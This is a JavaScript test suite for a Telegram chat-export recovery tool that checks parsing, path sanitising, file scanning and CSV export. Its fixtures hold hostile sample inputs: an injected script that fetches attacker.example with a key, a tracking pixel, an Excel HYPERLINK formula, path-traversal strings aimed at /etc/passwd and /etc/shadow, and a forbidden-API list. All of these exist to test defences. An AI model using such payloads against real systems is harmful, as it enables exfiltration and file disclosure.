import test from "node:test";
import assert from "node:assert/strict";
import {readFileSync} from "node:fs";
import {
  RECOVERY_LIMITS,parseTelegramJSON,parseTelegramHTML,scanSelectedFiles,
  normalizeTDLibPage,filterRecoveryRows,exportRecoveryJSON,exportRecoveryCSV,safeMediaReference
} from "../web/app/recovery_core.js";

const chatJSON=JSON.stringify({
  name:"Моята група",type:"private_group",id:12345,
  messages:[
    {id:12,date:"2026-10-02T10:00:00",from:"User",
      text:["Първа част ",{type:"bold",text:"втора част"}],photo:"photos/picture.jpg"},
    {id:11,date:"2026-10-01T10:00:00",from:"Admin",text:"=HYPERLINK(\"https://evil\")",
      file:"../secrets.txt"},
    {id:10,type:"service",date:"2026-09-01",actor:"Admin",text:""}
  ]
});
test("Telegram Desktop single chat JSON imports mixed text entities, authors and safe media",()=>{
 const rows=parseTelegramJSON(chatJSON);
 assert.equal(rows.length,3);
 assert.deepEqual(rows[0].media,[{field:"photo",path:"photos/picture.jpg"}]);
 assert.equal(rows[0].text,"Първа част втора част");
 assert.equal(rows[1].media.length,0);
 assert.equal(rows[2].sender,"Admin");
 assert.equal(rows[0].chat,"Моята група");
});
test("Telegram Desktop full-account JSON supports multiple chats and no contact/session blobs",()=>{
 const source=JSON.stringify({about:"Telegram export",personal_information:{phone_number:"PRIVATE"},
   chats:{list:[{name:"Група 1",messages:[{id:1,text:"One"}]},
                {name:"Група 2",messages:[{id:2,text:"Two"}]}]}});
 const rows=parseTelegramJSON(source);
 assert.deepEqual(rows.map(x=>x.chat),["Група 1","Група 2"]);
 assert.equal(exportRecoveryJSON(rows).includes("PRIVATE"),false);
 assert.equal(rows.every(x=>!Object.hasOwn(x,"session")&&!Object.hasOwn(x,"phone")),true);
});
test("reject malformed or unrelated JSON and enforce independent file size bound",()=>{
 for(const s of ["", "[]","{}","{\"messages\":null}", "{\"token\":\"secret\"}","{invalid}"])
   assert.throws(()=>parseTelegramJSON(s));
 assert.throws(()=>parseTelegramJSON("a".repeat(RECOVERY_LIMITS.maxFileBytes+1)),/8 MiB/);
 assert.throws(()=>parseTelegramJSON(JSON.stringify({name:"Chat",messages:Array.from(
   {length:RECOVERY_LIMITS.maxMessages+1},(_,i)=>({id:i+1,text:"test"}))})),/10 000/);
});
test("HTML import extracts Telegram Desktop messages without parsing HTML in a live DOM",()=>{
 const source=[
 '<!doctype html><html><body>',
 '<div class="message default clearfix" id="message14">',
 '<div class="pull_right date details" title="02.12.2026 10:01:00"></div>',
 '<div class="from_name">Админ</div>',
 '<div class="text">Здрасти &amp; welcome <b>текст</b><br>нов ред</div>',
 '</div>',
 '<div class="message default clearfix" id="message15">',
 '<div class="from_name">Потребител</div>',
 '<div class="text"><img src="https://attacker.example/pixel">Никой <script>fetch("https://attacker.example/?key=x")</script></div>',
 '</div></body></html>'
 ].join("\n");
 const rows=parseTelegramHTML(source);
 assert.equal(rows.length,2);
 assert.equal(rows[0].sender,"Админ");
 assert.equal(rows[0].text,"Здрасти & welcome текст\nнов ред");
 assert.match(rows[1].text,/Никой/);
 assert.equal(rows[1].text.includes("fetch("),false);
 assert.equal(rows[1].text.includes("<img"),false);
 assert.equal(rows[1].media.length,0);
});
test("no markup import from arbitrary HTML or enormous archive",()=>{
 for(const html of ["<html><body>nothing</body></html>","<div class=\"message\" id=\"message1\">Hello</div>", "<html>message</html>"])
   assert.throws(()=>parseTelegramHTML(html),/Telegram HTML/);
 assert.throws(()=>parseTelegramHTML("<html>"+("x".repeat(RECOVERY_LIMITS.maxFileBytes))+"</html>"),/8 MiB/);
});
test("safe media refs reject traversal, URLs, absolute disk paths, blank paths and controls",()=>{
 for(const path of ["../secret","files/../secret","/etc/passwd","C:\\Windows\\a","https://evil.example/x",
   "file:///etc/shadow","data:text/html,hi","a//b","a/./b","a\nb","",null])
   assert.equal(safeMediaReference(path),"",String(path));
 assert.equal(safeMediaReference("photos/pic.png"),"photos/pic.png");
});
test("scanner only counts file metadata, excludes Telegram account sessions and does not read File contents",()=>{
 const files=[
   {name:"result.json",size:5,webkitRelativePath:"MyBackup/result.json",text(){throw Error("read forbidden");}},
   {name:"photo.jpg",size:120,webkitRelativePath:"MyBackup/photos/photo.jpg",arrayBuffer(){throw Error("read forbidden");}},
   {name:"auth.session",size:10,webkitRelativePath:"MyBackup/auth.session"},
   {name:"map1",size:20,webkitRelativePath:"MyBackup/tdata/map1"},
   {name:"my.sqlite",size:42,webkitRelativePath:"MyBackup/my.sqlite"},
   {name:"document.pdf",size:200,webkitRelativePath:"MyBackup/files/document.pdf"}
 ];
 const scan=scanSelectedFiles(files);
 assert.equal(scan.scanned,6);
 assert.equal(scan.exports.length,1);
 assert.equal(scan.media.length,2);
 assert.equal(scan.ignored,3);
 assert.equal(scan.exports[0].bytes,5);
 assert.equal(scan.media.some(m=>m.name==="auth.session"),false);
 const json=JSON.parse(exportRecoveryJSON([],scan));
 assert.equal(json.inventory.media.length,2);
 assert.equal(json.inventory.ignored,3);
 assert.equal(json.messages.length,0);
 assert.throws(()=>scanSelectedFiles(Array.from({length:3001},()=>({name:"x.jpg",size:2}))),/много/);
});
test("TDLib normalizes only allowed chat messages and strips raw paths",()=>{
 const message={chat_id:12,id:77,date:1796112000,content:{"@type":"messageText",text:{text:"Hello"}}};
 const media={chat_id:12,id:76,date:1796112000,content:{"@type":"messageDocument",
    document:{file_name:"paper.pdf",document:{local:{path:"/private/device/session"}}}}};
 const page=normalizeTDLibPage({"@type":"messages",messages:[message,media,
   {chat_id:13,id:72,content:{"@type":"messageText",text:{text:"Wrong chat"}}}]},12);
 assert.deepEqual(page.map(x=>x.id),["77","76"]);
 assert.equal(page[0].text,"Hello");
 assert.equal(page[1].media[0].path,"paper.pdf");
 assert.equal(JSON.stringify(page).includes("/private/device"),false);
 const filtered=normalizeTDLibPage({"@type":"messages",messages:[
   {chat_id:12,id:99,can_be_saved:false,content:{"@type":"messageText",text:{text:"protected"}}},
   {chat_id:12,id:98,is_secret:true,content:{"@type":"messageText",text:{text:"secret"}}},
   {chat_id:12,id:97,content:{"@type":"messageExpiredPhoto"}},
   {chat_id:12,id:96,date:9999999999999,content:{"@type":"messageText",text:{text:"bad date"}}}
 ]},12);
 assert.deepEqual(filtered.map(x=>x.id),["96"]);
 assert.equal(filtered[0].date,"");
 assert.throws(()=>normalizeTDLibPage({messages:[]},12),/Невалиден/);
 assert.throws(()=>normalizeTDLibPage({"@type":"messages",messages:[]},0),/chat ID/);
});
test("search and downloadable JSON/CSV are local and CSV neutralizes Excel formulas",()=>{
 const rows=parseTelegramJSON(chatJSON);
 assert.equal(filterRecoveryRows(rows,"първа").length,1);
 assert.equal(filterRecoveryRows(rows,"admin").length,2);
 assert.equal(filterRecoveryRows(rows,"непознато").length,0);
 const json=JSON.parse(exportRecoveryJSON(rows));
 assert.equal(json.format,"dyrakdgram-recovery-1");
 assert.equal(json.count,3);
 const csv=exportRecoveryCSV(rows);
 assert.equal(csv.includes("=HYPERLINK"),true);
 assert.equal(csv.includes("'=HYPERLINK"),true);
 assert.equal(csv.startsWith("\uFEFF"),true);
});
test("static recovery modules never read OS Telegram tdata, fetch URLs or execute imported content",()=>{
 for(const filename of ["recovery_core.js","recovery_ui.js"]){
  const s=readFileSync(new URL("../web/app/"+filename,import.meta.url),"utf8");
  for(const forbidden of ["eval(","new Function(","fetch(","XMLHttpRequest",
   "indexedDB.","localStorage.","sessionStorage.","innerHTML =", "execSync(",
   "telegram_recovery.ps1","telegram_advanced_recovery.py"]){
     assert.equal(s.includes(forbidden),false,filename+" forbidden "+forbidden);
  }
 }
});
